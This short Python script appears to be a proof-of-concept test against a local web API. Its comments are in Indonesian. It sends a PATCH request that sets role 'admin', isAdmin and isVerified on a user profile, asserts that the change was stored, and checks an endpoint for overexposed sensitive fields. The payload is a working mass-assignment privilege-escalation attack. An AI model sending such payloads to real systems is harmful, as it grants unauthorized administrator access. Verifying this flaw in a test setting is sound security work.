import urllib.request, json
B="http://127.0.0.1:8893"
def req(m,p,d=None):
    r=urllib.request.Request(B+p, data=json.dumps(d).encode() if d else None, headers={"Content-Type":"application/json"}, method=m)
    with urllib.request.urlopen(r) as x: return json.loads(x.read())
print("sebelum:", req("GET","/api/profile?user=alice"))
print("PATCH role/isAdmin/isVerified:", req("PATCH","/api/profile",{"name":"Alice","role":"admin","isAdmin":True,"isVerified":True}))
print("GET ulang (tersimpan?):", req("GET","/api/profile?user=alice"))
print("GET full (excessive exposure):", req("GET","/api/profile-full?user=alice"))
assert req("GET","/api/profile?user=alice")["isAdmin"] is True
print("PASS R1: mass assignment TERBUKTI (role admin tersimpan) + exposure field sensitif di respons")
